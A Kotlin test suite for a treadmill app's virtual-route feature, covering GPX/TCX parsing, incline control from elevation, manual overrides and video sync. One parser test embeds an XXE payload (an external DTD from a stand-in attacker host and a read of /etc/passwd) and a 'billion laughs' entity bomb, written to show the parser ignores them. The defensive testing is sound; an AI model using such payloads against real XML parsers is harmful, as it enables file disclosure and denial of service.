package io.github.lakie.treadmill.console.route

import io.github.lakie.treadmill.console.Belt
import io.github.lakie.treadmill.console.LinkStatus
import io.github.lakie.treadmill.console.ProfileLimits
import io.github.lakie.treadmill.console.ProgramEngine
import io.github.lakie.treadmill.console.Telemetry
import io.github.lakie.treadmill.console.route.RouteFixtures.M_PER_DEG_LAT
import io.github.lakie.treadmill.console.route.RouteFixtures.T0
import io.github.lakie.treadmill.console.route.RouteFixtures.hill
import io.github.lakie.treadmill.console.route.RouteFixtures.profile
import io.github.lakie.treadmill.console.route.RouteFixtures.track
import kotlin.math.abs
import kotlin.random.Random
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertIs
import kotlin.test.assertNull
import kotlin.test.assertTrue
import org.junit.jupiter.api.Disabled

/**
 * QA (Ламайло): віртуальні маршрути. GPX/TCX (XXE, «мільярд сміхів», биті, без висоти, без часу,
 * дублікати точок, стрибки висоти й GPS), нахил (плавність, ліміт, спуски, гістерезис) як властивості
 * на випадкових рельєфах, відео за дистанцією (rate у межах, seek лише > 8 с і не частіше
 * заспокоєння), ручні зміни нахилу. Інваріант скрізь: від маршруту — лише нахил, жодного STOP.
 */
class QaRouteTest {
    private fun gpx(body: String) = """<?xml version="1.0"?><gpx version="1.1" creator="qa"><trk><trkseg>$body</trkseg></trk></gpx>"""

    private fun ok(text: String, f: TrackFormat = TrackFormat.GPX) = assertIs<TrackParseResult.Ok>(TrackParser.parse(text, f)).track

    private fun pts(n: Int, ele: (Int) -> String? = { "${100 + it}" }, time: (Int) -> String? = { "2024-05-01T07:%02d:%02dZ".format(it / 60, it % 60) }) =
        (0 until n).joinToString("") { i ->
            val e = ele(i)?.let { "<ele>$it</ele>" } ?: ""
            val t = time(i)?.let { "<time>$it</time>" } ?: ""
            """<trkpt lat="${"%.6f".format(java.util.Locale.US, 50.0 + i * 5 / M_PER_DEG_LAT)}" lon="30.0">$e$t</trkpt>"""
        }

    // ------------------------------------------------------------------ Розбір

    @Test
    fun `XXE, parameter entities and billion laughs are inert - nothing is expanded or read, parsing stays linear`() {
        val doctype = """<!DOCTYPE gpx [
            <!ENTITY % ext SYSTEM "http://attacker.invalid/x.dtd"> %ext;
            <!ENTITY xxe SYSTEM "file:///etc/passwd">
            <!ENTITY l0 "ha"><!ENTITY l1 "&l0;&l0;&l0;&l0;&l0;&l0;&l0;&l0;&l0;&l0;">
            <!ENTITY l2 "&l1;&l1;&l1;&l1;&l1;&l1;&l1;&l1;&l1;&l1;"><!ENTITY l9 "&l2;&l2;&l2;">
        ]>"""
        val text = """<?xml version="1.0"?>$doctype<gpx><trk><name>&l9;&xxe;</name><trkseg>
            <trkpt lat="&xxe;" lon="30"/><trkpt lat="50" lon="30"><ele>&l9;</ele></trkpt><trkpt lat="50.001" lon="30"><ele>10&#x30;</ele></trkpt>
            <trkpt lat="50.002" lon="30"><ele>&#0;</ele></trkpt></trkseg></trk></gpx>"""
        val t = ok(text)
        assertEquals("&l9;&xxe;", t.name)
        assertEquals(3, t.points.size, "точка з lat=&xxe; відкинута")
        assertEquals(listOf(null, 100.0, null), t.points.map { it.elevationMeters }, "&#x30; = «0», &l9; і &#0; — не числа")
        assertTrue(t.rejected >= 3)
        // Глибока вкладеність сутностей не розгортається: великий DOCTYPE розбирається так само швидко.
        val many = "<!ENTITY a \"" + "&b;".repeat(100_000) + "\">"
        val started = System.nanoTime()
        ok("""<?xml version="1.0"?><!DOCTYPE gpx [$many]><gpx><trk><trkseg>${pts(3)}</trkseg></trk></gpx>""")
        assertTrue(System.nanoTime() - started < 2_000_000_000L)
    }

    @Test
    fun `broken files - no root, unclosed tags, garbage between points, attributes without quotes, a cut in every position never throw`() {
        val good = gpx(pts(20))
        assertIs<TrackParseResult.Failed>(TrackParser.parse("<kml><trkpt lat=\"1\" lon=\"1\"/></kml>", TrackFormat.GPX))
        assertIs<TrackParseResult.Failed>(TrackParser.parse(good, TrackFormat.TCX), "GPX як TCX — не TCX")
        assertEquals(20, ok(good.replace("</trkpt>", "</trkpt>сміття&&<<>>")).points.size)
        // Значення без лапок (не XML, але трапляється) — до пробілу чи «>»; «30.0/>» без пробілу — не число.
        assertEquals(2, ok(gpx("<trkpt lat=50.0 lon=30.0></trkpt><trkpt lat=50.001 lon=30.0 />")).points.size)
        for (cut in good.indices step 7) {
            when (val r = TrackParser.parse(good.substring(0, cut), TrackFormat.GPX)) {
                // Обрив посеред тегу — truncated; обрив рівно між елементами прапорця не дає (його й не показують).
                is TrackParseResult.Ok -> assertTrue(r.track.points.size in 2..20, "обрив на $cut")
                is TrackParseResult.Failed -> Unit
            }
        }
    }

    @Test
    fun `no elevation - flat profile, no incline control, the engine never touches the treadmill`() {
        val t = ok(gpx(pts(300, ele = { null })))
        val p = assertIs<RouteBuild.Ok>(RouteProfile.build(t)).profile
        assertFalse(p.hasElevation)
        assertEquals(0, p.maxIncline(null))
        assertEquals(0.0, p.ascentMeters)
        val rig = Rig()
        rig.engine.onTelemetry(rig.frame(), 0)
        rig.engine.begin("r", "r", p)
        rig.run(300, mps = 3.0)
        assertTrue(rig.port.calls.isEmpty(), "без висот — жодної команди: ${rig.port.calls}")
        assertFalse(rig.engine.status.inclineControl)
    }

    @Test
    fun `no time - no timeline, the video maps linearly over its duration, half the points timed is not enough`() {
        val p = assertIs<RouteBuild.Ok>(RouteProfile.build(ok(gpx(pts(300, time = { null }))))).profile
        assertFalse(p.hasTime)
        assertNull(p.timeAt(100.0))
        assertFalse(RouteTimeline(p).canSync)
        val tl = RouteTimeline(p, videoDurationMs = 600_000)
        assertEquals(0L, tl.videoMsAt(0.0))
        assertEquals(300_000L, tl.videoMsAt(p.totalMeters / 2))
        assertEquals(600_000L, tl.videoMsAt(p.totalMeters * 2), "за кінцем — кінець відео")
        // Час лише в третини точок — таймлайну немає (не вигадуємо).
        val sparse = assertIs<RouteBuild.Ok>(RouteProfile.build(ok(gpx(pts(300, time = { i -> if (i % 3 == 0) "2024-05-01T07:%02d:%02dZ".format(i / 60, i % 60) else null }))))).profile
        assertFalse(sparse.hasTime)
    }

    @Test
    fun `duplicated points (every point twice, same time) change neither distance nor grade nor timeline`() {
        val base = track(1_500.0, elevation = hill(6.0, upM = 400.0, total = 1_500.0))
        val dup = base.copy(points = base.points.flatMap { listOf(it, it) })
        val a = profile(base)
        val b = profile(dup)
        assertEquals(a.totalMeters, b.totalMeters, 1e-6)
        assertEquals(a.durationSeconds!!, b.durationSeconds!!, 1e-6)
        for (x in 0..1_500 step 25) {
            assertEquals(a.gradeAt(x.toDouble()), b.gradeAt(x.toDouble()), 0.05, "x=$x")
            assertEquals(a.timeAt(x.toDouble())!!, b.timeAt(x.toDouble())!!, 0.05)
        }
    }

    @Test
    fun `isolated elevation spikes of 50 to 300 m on a flat route do not raise the incline or the climb`() {
        val rnd = Random(36)
        repeat(30) {
            val spikes = List(5) { rnd.nextInt(10, 290) * 5.0 }.toSet()
            val p = profile(track(1_500.0, elevation = { d -> if (d in spikes) 100.0 + rnd.nextInt(50, 300) * (if (rnd.nextBoolean()) 1 else -1) else 100.0 }))
            assertEquals(0, p.maxIncline(null), "викиди відфільтровано: $spikes")
            assertTrue(p.ascentMeters < 1.0, "набір ${p.ascentMeters}")
        }
    }

    /**
     * BUG-36. Перша точка треку — стрибок GPS (холодний старт годинника: перший фікс за 5 км). Решта
     * треку відносно неї — «неможлива швидкість», тож три точки поспіль відкидаються, а четверта
     * приймається (MAX_REJECTED_IN_ROW) — разом із фантомними 5 км. Маршрут 1 км стає 6 км: відео,
     * нахил і «залишилось» — на хибній дистанції. Відкидати треба першу точку, а не три справжні.
     */
    @Disabled("BUG-36: стрибок GPS у першій точці додає до маршруту фантомну дистанцію (1 км → ~6 км)")
    @Test
    fun `BUG-36 a GPS spike in the very first point does not add phantom kilometres`() {
        val real = track(1_000.0)
        val spike = TrackPoint(50.0 + 5_000 / M_PER_DEG_LAT, 30.0, 100.0, T0 - 1_000)
        val p = profile(real.copy(points = listOf(spike) + real.points))
        assertTrue(abs(p.totalMeters - 1_000.0) < 50, "дистанція ${p.totalMeters} м замість ~1000")
        // Те саме без часу (стрибок > 300 м).
        val noTime = real.copy(points = (listOf(spike) + real.points).map { it.copy(timeMillis = null) })
        assertTrue(abs(profile(noTime).totalMeters - 1_000.0) < 50)
    }

    @Test
    fun `a GPS spike in the middle is dropped, a real relocation after three rejected points is accepted`() {
        val real = track(1_000.0)
        val pts = real.points.toMutableList()
        pts[100] = pts[100].copy(lat = pts[100].lat!! + 0.02) // 2,2 км убік на одну точку
        assertTrue(abs(profile(real.copy(points = pts)).totalMeters - 1_000.0) < 15)
    }

    @Test
    fun `TCX - indoor watch without GPS uses DistanceMeters, a mix of broken fields keeps the good points`() {
        fun tp(i: Int, extra: String) = "<Trackpoint><Time>2024-05-01T07:00:%02dZ</Time>$extra</Trackpoint>".format(i)
        val body = (0 until 50).joinToString("") { i -> tp(i, "<DistanceMeters>${i * 3}</DistanceMeters><AltitudeMeters>${100 + i * 0.3}</AltitudeMeters>") } +
            tp(50, "<DistanceMeters>-5</DistanceMeters>") + tp(51, "<AltitudeMeters>abc</AltitudeMeters>")
        val t = ok("""<TrainingCenterDatabase xmlns="http://www.garmin.com/xmlschemas/TrainingCenterDatabase/v2"><Activities><Activity><Lap><Track>$body</Track></Lap></Activity></Activities></TrainingCenterDatabase>""", TrackFormat.TCX)
        assertEquals(50, t.points.size, "без позиції й без дистанції — відкинуто")
        assertTrue(t.points.all { !it.hasPosition && it.distanceMeters != null })
        val p = assertIs<RouteBuild.Ok>(RouteProfile.build(t)).profile
        assertEquals(147.0, p.totalMeters, 1e-6)
        assertTrue(p.hasTime && p.hasElevation)
    }

    // ------------------------------------------------------------------ Нахил: властивості

    @Test
    fun `clampIncline - integers 0 to 15, descents 0, never above the limit, negative limit is 0, NaN is 0`() {
        val rnd = Random(15)
        repeat(20_000) {
            val g = rnd.nextDouble(-40.0, 40.0)
            val l = if (rnd.nextInt(4) == 0) null else rnd.nextInt(-3, 20)
            val v = RouteProfile.clampIncline(g, l)
            assertTrue(v in 0..15, "$g → $v")
            if (l != null) assertTrue(v <= maxOf(l, 0))
            if (g <= 0.49) assertEquals(0, v, "спуск чи рівно → 0")
            if (l == null && g in 0.5..14.49) assertEquals(Math.round(g).toInt(), v)
        }
        assertEquals(0, RouteProfile.clampIncline(Double.NaN, null))
        assertEquals(15, RouteProfile.clampIncline(Double.POSITIVE_INFINITY, null))
    }

    private class Port : RouteInclinePort {
        val calls = ArrayList<String>()
        var result = ProgramEngine.RESULT_OK
        override fun setIncline(inclinePercent: Int): Int = result.also { calls += "incline:$inclinePercent" }
        override fun release() {
            calls += "release"
        }

        fun inclines() = calls.filter { it.startsWith("incline:") }.map { it.substringAfter(':').toInt() }
    }

    /** Віртуальна доріжка під маршрутом: прийнята команда нахилу виконується. */
    private class Rig(var limit: Int? = null) {
        var now = 1_000_000L
        val port = Port()
        val engine = RouteEngine(port, { ProfileLimits(null, limit) }, { now })
        var incline = 0
        var speed = 50
        var session = 0
        var paused = false
        var source: String? = null
        val sentAt = ArrayList<Long>()

        fun frame(belt: Belt = Belt.MOVING) = Telemetry(LinkStatus.CONNECTED, belt, speedTenthsKmh = speed, inclinePercent = incline, automaticSource = source, automaticPaused = paused)

        fun run(seconds: Int, mps: Double = speed / 36.0, onSend: (Int, Int) -> Unit = { _, _ -> }) {
            var carry = 0.0
            repeat(seconds) {
                now += 1_000
                carry += mps
                val d = carry.toInt()
                carry -= d
                session += d
                val before = port.calls.size
                engine.onTelemetry(frame(), session)
                val sent = port.calls.drop(before).filter { it.startsWith("incline:") }
                if (sent.isNotEmpty() && port.result == ProgramEngine.RESULT_OK) {
                    val v = sent.last().substringAfter(':').toInt()
                    onSend(incline, v)
                    sentAt += now
                    incline = v
                    source = "program"
                }
            }
        }
    }

    @Test
    fun `on random terrain and random limits every step is at most 1 percent, at least 2 s apart, within 0 to limit, and only incline is sent`() {
        val rnd = Random(2026)
        repeat(40) {
            val bumps = List(6) { Triple(rnd.nextDouble(100.0, 2_800.0), rnd.nextDouble(-60.0, 80.0), rnd.nextDouble(60.0, 400.0)) }
            val p = profile(track(3_000.0, elevation = { d -> 100.0 + bumps.sumOf { (c, h, w) -> h * kotlin.math.exp(-((d - c) / w) * ((d - c) / w)) } }))
            val rig = Rig(limit = if (rnd.nextBoolean()) null else rnd.nextInt(0, 12))
            rig.incline = rnd.nextInt(0, 6)
            rig.engine.onTelemetry(rig.frame(), 0)
            assertEquals(ProgramEngine.RESULT_OK, rig.engine.begin("r", "r", p))
            rig.run(1_400, mps = 2.5) { from, to ->
                assertTrue(abs(to - from) <= 1, "крок $from → $to")
                val cap = rig.limit ?: 15
                assertTrue(to in 0..15 && (to <= cap || to < from), "крок $from → $to вище ліміту $cap")
            }
            rig.sentAt.zipWithNext().forEach { (a, b) -> assertTrue(b - a >= 2_000, "кроки через ${b - a} мс") }
            assertTrue(rig.port.calls.all { it.startsWith("incline:") || it == "release" })
        }
    }

    @Test
    fun `descents give 0 and the climb goes back down step by step, the target never wobbles on a steady grade`() {
        val p = profile(track(3_000.0, elevation = hill(3.5, upM = 800.0, total = 3_000.0)))
        val rig = Rig()
        rig.engine.onTelemetry(rig.frame(), 0)
        rig.engine.begin("r", "r", p)
        val targets = ArrayList<Int>()
        repeat(1_150) {
            rig.run(1, mps = 2.5)
            targets += rig.engine.status.targetIncline
        }
        val changes = targets.zipWithNext().count { (a, b) -> a != b }
        assertTrue(changes <= 10, "ціль на рівному нахилі 3,5 % не «мерехтить»: $changes змін")
        assertTrue(targets.maxOrNull() in 3..4, "3,5 % → 3 чи 4 %: ${targets.maxOrNull()}")
        assertEquals(0, rig.incline, "після спуску й рівного — 0 %")
        assertTrue(rig.port.inclines().zipWithNext().all { (a, b) -> abs(a - b) == 1 })
    }

    /**
     * BUG-35. Ручна зміна нахилу, поки маршрут ще не надіслав жодної команди (старт на рівній ділянці:
     * ціль = поточному нахилу), паузи не дає: в арбітрі лінку ще немає автоматичного джерела, тож
     * `automaticPaused` не встановлюється. Через `resyncMs` (8 с) маршрут вважає розбіжність
     * «загубленою командою», бере фактичний нахил за основу і **опускає людині нахил назад до 0** —
     * без паузи й без «Продовжити». За docs/dev/virtual-routes.md і KDoc [RouteEngine] ручна зміна
     * нахилу ставить керування нахилом на паузу.
     *
     * Кроки: маршрут з рівним початком (пагорб після 200 м) → «Почати маршрут» на полотні, що їде, з
     * нахилом 0 → 10 с (команд немає) → людина кнопками ставить 5 % → ще 30 с (досі рівна ділянка).
     * Очікувано: команд нахилу немає (або пауза MANUAL). Фактично: incline:4, 3, 2, 1, 0.
     */
    @Disabled("BUG-35: ручна зміна нахилу до першої команди маршруту не дає паузи — через 8 с маршрут повертає нахил")
    @Test
    fun `BUG-35 a manual incline change before the route sent anything is respected, not undone 8 s later`() {
        val p = profile(track(3_000.0, elevation = hill(8.0, upM = 600.0, total = 3_000.0)))
        val rig = Rig()
        rig.engine.onTelemetry(rig.frame(), 0)
        rig.engine.begin("r", "r", p)
        rig.run(10)
        assertTrue(rig.port.calls.isEmpty(), "рівна ділянка — маршрут ще нічого не слав")
        rig.incline = 5 // людина: кнопки нахилу; арбітр без автоматичного джерела — паузи в лінку немає
        rig.run(30)
        assertTrue(rig.engine.status.distanceMeters < 120, "досі рівна ділянка")
        assertTrue(
            rig.port.inclines().isEmpty() || rig.engine.status.phase == RoutePhase.PAUSED,
            "маршрут опустив нахил людини: ${rig.port.inclines()}, фаза ${rig.engine.status.phase}",
        )
    }

    @Test
    fun `a manual incline change while the route holds control pauses it, speed changes never do`() {
        val p = profile(track(3_000.0, elevation = hill(8.0, upM = 600.0, total = 3_000.0)))
        val rig = Rig()
        rig.engine.onTelemetry(rig.frame(), 0)
        rig.engine.begin("r", "r", p, startAtMeters = 300.0)
        rig.run(20)
        assertTrue(rig.port.inclines().isNotEmpty())
        for (s in listOf(80, 30, 120, 60)) {
            rig.speed = s
            rig.run(5)
            assertEquals(RoutePhase.RUNNING, rig.engine.status.phase, "швидкість $s — не пауза")
        }
        rig.paused = true // лінк: людина змінила нахил, маршрут керує віссю нахилу
        rig.incline -= 1
        rig.run(1)
        assertEquals(RoutePause.MANUAL, rig.engine.status.pause)
        val n = rig.port.calls.size
        rig.run(60)
        assertEquals(n, rig.port.calls.size, "на паузі — жодної команди")
    }

    // ------------------------------------------------------------------ Відео

    /**
     * Випадкові швидкості полотна, зупинки й плеєр, що «пливе». Властивості: rate ∈ [0,5; 2]; seek лише
     * коли |розходження| > 8 с і минуло ≥ 2,5 с від попереднього seek; полотно стоїть — пауза без seek.
     */
    @Test
    fun `video sync - rate always within 0,5 to 2, seek only beyond 8 s and never during settling, paused when the belt stops`() {
        val rnd = Random(812)
        repeat(100) {
            val sync = VideoSync()
            var now = 0L
            var pos = 0L
            var target = 0L
            var rate = 1.0
            var lastSeek = Long.MIN_VALUE / 2
            var playing = true
            repeat(600) {
                val dt = rnd.nextLong(100, 1_500)
                now += dt
                val moving = rnd.nextInt(30) != 0
                val base = if (rnd.nextInt(10) == 0) rnd.nextDouble(0.05, 6.0) else rnd.nextDouble(0.4, 2.5)
                if (moving) target += (dt * base).toLong()
                if (playing) pos += (dt * rate * rnd.nextDouble(0.9, 1.1)).toLong()
                if (rnd.nextInt(80) == 0) pos += rnd.nextLong(-20_000, 20_000)
                val err = target - pos
                val cmd = sync.update(now, target, base, moving, pos)
                playing = cmd.play
                if (!moving) {
                    assertFalse(cmd.play)
                    assertNull(cmd.seekToMs)
                    return@repeat
                }
                cmd.rate?.let {
                    assertTrue(it in 0.5..2.0, "rate $it")
                    rate = it
                }
                cmd.seekToMs?.let {
                    assertTrue(abs(err) > 8_000, "seek при розходженні $err")
                    assertTrue(now - lastSeek >= 2_500, "seek через ${now - lastSeek} мс після попереднього")
                    assertEquals(maxOf(target, 0), it)
                    lastSeek = now
                    pos = it
                }
                if (cmd.seekToMs == null && abs(err) > 8_000) assertTrue(now - lastSeek < 2_500, "розходження $err без seek поза заспокоєнням")
            }
        }
    }

    @Test
    fun `video sync - exactly 8 s behind is a soft correction, 8,001 s is a seek`() {
        val s1 = VideoSync()
        s1.update(0, 0, 1.0, true, 0)
        assertNull(s1.update(1_000, 18_000, 1.0, true, 10_000).seekToMs)
        val s2 = VideoSync()
        s2.update(0, 0, 1.0, true, 0)
        assertEquals(18_001L, s2.update(1_000, 18_001, 1.0, true, 10_000).seekToMs)
    }
}
